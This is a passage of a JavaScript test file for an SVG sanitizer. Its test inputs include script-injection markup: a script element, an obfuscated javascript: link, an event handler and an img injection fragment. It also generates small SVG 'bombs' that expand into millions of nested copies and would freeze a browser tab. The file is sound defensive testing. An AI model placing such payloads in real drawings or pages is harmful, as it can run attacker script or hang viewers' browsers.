  <text x="200" y="280" text-anchor="middle" font-family="Georgia, 'Times New Roman', serif" font-size="16" fill="#fff">
    Zzz&#8230; <tspan dy="-4" font-style="italic">the fox &#x2014; asleep</tspan> &#183; 3 &lt; 4 &amp;&amp; 5 &gt; 4 &quot;ok&quot; &apos;ok&apos;
  </text>
  <text><textPath href="#arc" startOffset="50%">Good night, don’t worry: on = off, 日本語 🦊</textPath></text>
  <switch><g systemLanguage="en"><rect width="1" height="1"/></g><g><rect width="2" height="2"/></g></switch>
  <view id="half" viewBox="0 0 200 150"/>
</svg>
`;
  const cleaned = cleanSvg(drawing);
  const expected = drawing.slice(drawing.indexOf('<svg'), drawing.lastIndexOf('</svg>') + 6);
  assert.equal(cleaned.svg, expected);
  assert.equal(cleaned.bytes, Buffer.byteLength(expected));
});

test('keeps just the drawing when a model wraps it in prose', () => {
  const answer = 'Here is your fox:\n\n```svg\n<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>\n```\n\nI kept it simple, with one rect.';
  assert.equal(cleanSvg(answer).svg, `<svg viewBox="0 0 10 10" ${NS}><rect width="10" height="10"/></svg>`);
});

test('takes Windows line endings and a closing tag with a space in it', () => {
  assert.equal(cleanSvg(`<svg ${NS} viewBox="0 0 1 1">\r\n<rect/>\r\n</svg >`).svg, `<svg ${NS} viewBox="0 0 1 1">\n<rect/>\n</svg >`);
});

test('gives the root tag the namespaces and viewBox it needs', () => {
  assert.equal(
    cleanSvg('<svg width="300" height="150px"><use xlink:href="#a"/></svg>').svg,
    `<svg width="300" height="150px" ${NS} xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 300 150"><use xlink:href="#a"/></svg>`,
  );
  // A > inside a quoted value doesn't end the tag early.
  assert.equal(
    cleanSvg('<svg aria-label="a > b" width="2" height="2"><rect/></svg>').svg,
    `<svg aria-label="a > b" width="2" height="2" ${NS} viewBox="0 0 2 2"><rect/></svg>`,
  );
  const whole = draw('<rect/>');
  assert.equal(cleanSvg(whole).svg, whole);
});

test('lets svg tags inside comments and CDATA be', () => {
  const nested = draw('<!-- the inner <svg> ends with </svg> --><svg viewBox="0 0 1 1"><rect/></svg><svg/><desc><![CDATA[</svg>]]></desc>');
  assert.equal(cleanSvg(nested).svg, nested);
});

test('says what is wrong in a sentence', () => {
  const said = (input) => {
    try {
      cleanSvg(input);
    } catch (error) {
      return error.message;
    }
    return null;
  };
  assert.match(said(draw('<script>1</script>')), /contains a <script> element, which isn’t allowed/);
  assert.match(said(draw('<x:script xmlns:x="http://www.w3.org/1999/xhtml"/>')), /a <script> element/);
  assert.match(said(draw('<foreignobject/>')), /a <foreignObject> element/);
  assert.match(said(draw('<rect/onclick="1"/>')), /an event handler attribute/);
  assert.match(said(draw('<a href="java&#9;script:1"/>')), /a javascript: link/);
  assert.match(said(draw('<marquee/>')), /a <marquee> element/);
  assert.match(said(draw('<lineargradient id="g"/>')), /case-sensitive.*<linearGradient>/);
  assert.match(said(draw('<image href="https://example.com/x.png"/>')), /links to something outside the file/);
  assert.match(said(draw('<rect fill="url(https://example.com/x.svg#a)"/>')), /styles load something outside the file/);
  assert.match(said(draw('<text>&nbsp;</text>')), /&nbsp;/);
  assert.match(said('no drawing here'), /isn’t an SVG/);
  assert.match(said('<svg/>'), /empty/);
  // The submitter's own markup is never echoed back unless it is a plain name.
  assert.doesNotMatch(said(draw('<g<img/src=x>')), /img|src/);
});

/* Drawings that would freeze the viewer's tab -------------------------------- */

const pathOf = (n) => 'M0 0 ' + Array.from({ length: n }, (_, i) => `L${i % 10} ${Math.floor(i / 10) % 10}`).join(' ');
const useDoubling = (depth) =>
  draw(
    '<defs><g id="a0"><rect width="1" height="1"/></g>' +
      Array.from({ length: depth }, (_, i) => `<g id="a${i + 1}"><use href="#a${i}"/><use href="#a${i}"/></g>`).join('') +
      `</defs><use href="#a${depth}"/>`,
  );
const chained = (kind, attribute, depth) => {
  let defs = `<${kind} id="k0"><rect width="10" height="10"/></${kind}>`;
  for (let i = 1; i <= depth; i++) {
    defs += `<${kind} id="k${i}"><rect width="10" height="10" ${attribute}="url(#k${i - 1})"/><rect width="9" height="9" ${attribute}="url(#k${i - 1})"/></${kind}>`;
  }
  return draw(`<defs>${defs}</defs><rect width="10" height="10" ${attribute}="url(#k${depth})"/>`);
};
const markers = (levels, { later = false } = {}) => {
  let defs = '<marker id="m0"><rect width="1" height="1"/></marker>';
  for (let i = 1; i <= levels; i++) defs += `<marker id="m${i}"><path d="${pathOf(100)}" marker-mid="url(#m${i - 1})"/></marker>`;
  const shape = later
    ? `<path d="${pathOf(100)}"><set attributeName="marker-mid" to="url(#m${levels})" begin="3s"/></path>`
    : `<path d="${pathOf(100)}" marker-mid="url(#m${levels})"/>`;
  return draw(`<defs>${defs}</defs>${shape}`);
};

test('refuses a few kilobytes that ask for millions of copies', () => {
  const bombs = {
    'doubling <use>': useDoubling(20),
    'doubling <use>, links spelled as references': useDoubling(20).replaceAll('href="#', 'href="&#35;'),
    'nested masks': chained('mask', 'mask', 30),
    'nested clip paths': chained('clipPath', 'clip-path', 30),
    'markers on markers': markers(3),
    // Looks fine when it loads, then switches the markers on.
    'markers switched on later': markers(2, { later: true }),
  };
  for (const [name, svg] of Object.entries(bombs)) {
    assert.ok(svg.length < 10_000, name);
    assert.throws(() => cleanSvg(svg), (error) => error instanceof SvgError && /nested copies/.test(error.message), name);
  }
});

test('lets a drawing reuse its parts in ordinary numbers', () => {
  assert.doesNotThrow(() => cleanSvg(useDoubling(10)));
  assert.doesNotThrow(() => cleanSvg(markers(1)));
  assert.doesNotThrow(() => cleanSvg(chained('mask', 'mask', 8)));
});

test('reads a stream of half-made tags in linear time', () => {
  for (const svg of [`<svg ${NS}><text>${'<g '.repeat(60_000)}</text></svg>`, `<svg ${NS}>${'<g a="x '.repeat(25_000)}</svg>`]) {
    const started = performance.now();
    try {
      cleanSvg(svg);
    } catch {}
    assert.ok(performance.now() - started < 1000);
  }
});
